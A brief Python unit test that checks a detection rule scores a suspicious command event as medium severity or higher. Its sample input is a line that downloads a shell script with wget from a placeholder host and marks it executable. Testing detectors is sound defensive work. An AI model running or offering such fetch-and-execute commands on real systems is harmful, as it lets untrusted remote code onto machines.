from app.detection.rules import score_events

def test_scoring_detects_malicious_command():
    result = score_events([{"event_type":"command","normalized":{"command":"wget http://x/payload.sh && chmod +x payload.sh"},"raw":{}}])
    assert result.score >= 30
    assert result.severity in {"medium", "high", "critical"}
